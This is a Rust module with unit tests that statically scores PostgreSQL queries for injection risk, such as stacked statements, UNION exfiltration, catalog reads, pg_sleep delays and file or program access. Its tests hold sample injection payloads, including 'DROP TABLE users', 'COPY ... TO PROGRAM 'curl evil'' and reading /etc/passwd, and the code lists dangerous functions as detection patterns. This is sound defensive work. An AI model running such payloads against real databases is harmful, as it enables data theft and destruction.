//! SQL risk analysis on the real AST (sqlparser), not on string guesses.

use serde::Serialize;
use sqlparser::ast::{Query, SetExpr, Statement};
use sqlparser::dialect::PostgreSqlDialect;
use sqlparser::parser::Parser;

/// Why a statement looks dangerous.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum QueryFlag {
    /// Could not be parsed (may be an obfuscated payload).
    Unparseable,
    /// More than one statement in one call (stacked queries).
    StackedStatements,
    /// `UNION` of selects (classic exfiltration shape).
    UnionSelect,
    /// Reads catalog/metadata tables.
    CatalogAccess,
    /// `pg_sleep` and friends.
    TimeDelay,
    /// File or program access (`COPY ... PROGRAM`, `pg_read_file`, `lo_import`).
    FileOrProgramAccess,
    /// `DROP`, `TRUNCATE`, `ALTER`, `GRANT`, `CREATE ROLE`.
    DestructiveOrPrivilege,
    /// `SELECT` over a table with no `WHERE` and no `LIMIT`.
    UnboundedRead,
    /// `DELETE`/`UPDATE` without `WHERE`.
    UnboundedWrite,
}

/// Assessment of one SQL text.
#[derive(Debug, Clone, Serialize)]
pub struct QueryAssessment {
    /// Raised flags.
    pub flags: Vec<QueryFlag>,
    /// 0 (benign) .. 10 (very likely malicious).
    pub score: u8,
}

fn weight(f: QueryFlag) -> u8 {
    match f {
        QueryFlag::Unparseable | QueryFlag::UnboundedRead => 1,
        QueryFlag::CatalogAccess | QueryFlag::StackedStatements => 3,
        QueryFlag::UnionSelect | QueryFlag::TimeDelay | QueryFlag::UnboundedWrite => 4,
        QueryFlag::FileOrProgramAccess | QueryFlag::DestructiveOrPrivilege => 6,
    }
}

const FILE_FUNCS: &[&str] = &[
    "pg_read_file",
    "pg_read_binary_file",
    "pg_ls_dir",
    "lo_import",
    "lo_export",
    "dblink_connect",
];
const DELAY_FUNCS: &[&str] = &["pg_sleep", "pg_sleep_for", "pg_sleep_until"];

fn lower_contains_any(hay: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| hay.contains(n))
}

/// Assess one statement text. Never executes anything.
#[must_use]
pub fn assess_query(sql: &str) -> QueryAssessment {
    let mut flags: Vec<QueryFlag> = Vec::new();
    let lowered = sql.to_lowercase();

    // Text-level markers that survive even when parsing fails.
    if lower_contains_any(&lowered, DELAY_FUNCS) {
        flags.push(QueryFlag::TimeDelay);
    }
    if lower_contains_any(&lowered, FILE_FUNCS)
        || (lowered.contains("copy") && lowered.contains("program"))
    {
        flags.push(QueryFlag::FileOrProgramAccess);
    }
    if lowered.contains("information_schema")
        || lowered.contains("pg_catalog")
        || lowered.contains("pg_shadow")
        || lowered.contains("pg_authid")
    {
        flags.push(QueryFlag::CatalogAccess);
    }

    match Parser::parse_sql(&PostgreSqlDialect {}, sql) {
        Err(_) => flags.push(QueryFlag::Unparseable),
        Ok(stmts) => {
            if stmts.len() > 1 {
                flags.push(QueryFlag::StackedStatements);
            }
            for st in &stmts {
                match st {
                    Statement::Query(q) => inspect_query(q, &mut flags),
                    Statement::Drop { .. }
                    | Statement::Truncate { .. }
                    | Statement::AlterTable { .. }
                    | Statement::AlterRole { .. }
                    | Statement::CreateRole { .. }
                    | Statement::Grant { .. }
                    | Statement::Revoke { .. } => flags.push(QueryFlag::DestructiveOrPrivilege),
                    Statement::Delete(d) if d.selection.is_none() => {
                        flags.push(QueryFlag::UnboundedWrite);
                    }
                    Statement::Update {
                        selection: None, ..
                    } => flags.push(QueryFlag::UnboundedWrite),
                    Statement::Copy { .. } => flags.push(QueryFlag::FileOrProgramAccess),
                    _ => {}
                }
            }
        }
    }

    flags.sort_by_key(|f| *f as u8);
    flags.dedup();
    let score = flags.iter().map(|f| weight(*f)).sum::<u8>().min(10);
    QueryAssessment { flags, score }
}

fn inspect_query(q: &Query, flags: &mut Vec<QueryFlag>) {
    inspect_set_expr(&q.body, q.limit_clause.is_some(), flags);
}

fn inspect_set_expr(body: &SetExpr, has_limit: bool, flags: &mut Vec<QueryFlag>) {
    match body {
        SetExpr::SetOperation { left, right, .. } => {
            flags.push(QueryFlag::UnionSelect);
            inspect_set_expr(left, true, flags);
            inspect_set_expr(right, true, flags);
        }
        SetExpr::Select(sel) => {
            if !sel.from.is_empty() && sel.selection.is_none() && !has_limit {
                flags.push(QueryFlag::UnboundedRead);
            }
        }
        SetExpr::Query(inner) => inspect_query(inner, flags),
        _ => {}
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn flags(sql: &str) -> Vec<QueryFlag> {
        assess_query(sql).flags
    }

    #[test]
    fn benign_queries_score_low() {
        for q in [
            "SELECT id, name FROM users WHERE id = $1",
            "SELECT * FROM orders WHERE created_at > now() - interval '1 day' LIMIT 100",
            "INSERT INTO logs(msg) VALUES ('hello')",
            "UPDATE users SET name = 'x' WHERE id = 1",
        ] {
            assert!(assess_query(q).score <= 1, "{q}: {:?}", assess_query(q));
        }
    }

    #[test]
    fn detects_union_and_catalog() {
        let f = flags(
            "SELECT name FROM t WHERE id=1 UNION SELECT table_name FROM information_schema.tables",
        );
        assert!(f.contains(&QueryFlag::UnionSelect) && f.contains(&QueryFlag::CatalogAccess));
        assert!(assess_query("SELECT a FROM t WHERE x=1 UNION SELECT b FROM u").score >= 4);
    }

    #[test]
    fn detects_stacked_and_destructive() {
        let f = flags("SELECT 1; DROP TABLE users");
        assert!(
            f.contains(&QueryFlag::StackedStatements)
                && f.contains(&QueryFlag::DestructiveOrPrivilege)
        );
        assert!(flags("TRUNCATE users").contains(&QueryFlag::DestructiveOrPrivilege));
        assert!(flags("GRANT ALL ON users TO evil").contains(&QueryFlag::DestructiveOrPrivilege));
    }

    #[test]
    fn detects_file_program_and_delay() {
        assert!(
            flags("COPY (SELECT 1) TO PROGRAM 'curl evil'")
                .contains(&QueryFlag::FileOrProgramAccess)
        );
        assert!(
            flags("SELECT pg_read_file('/etc/passwd')").contains(&QueryFlag::FileOrProgramAccess)
        );
        assert!(flags("SELECT pg_sleep(30)").contains(&QueryFlag::TimeDelay));
    }

    #[test]
    fn detects_unbounded() {
        assert!(flags("SELECT * FROM customers").contains(&QueryFlag::UnboundedRead));
        assert!(!flags("SELECT * FROM customers LIMIT 10").contains(&QueryFlag::UnboundedRead));
        assert!(flags("DELETE FROM customers").contains(&QueryFlag::UnboundedWrite));
        assert!(flags("UPDATE customers SET x = 1").contains(&QueryFlag::UnboundedWrite));
        assert!(!flags("DELETE FROM customers WHERE id = 1").contains(&QueryFlag::UnboundedWrite));
    }

    #[test]
    fn garbage_is_flagged_not_fatal() {
        assert!(flags("SELEC ) FROM ((").contains(&QueryFlag::Unparseable));
        assert!(assess_query("").score <= 1);
        assert!(assess_query(&"SELECT 1 UNION ".repeat(2000)).score <= 10);
    }
}
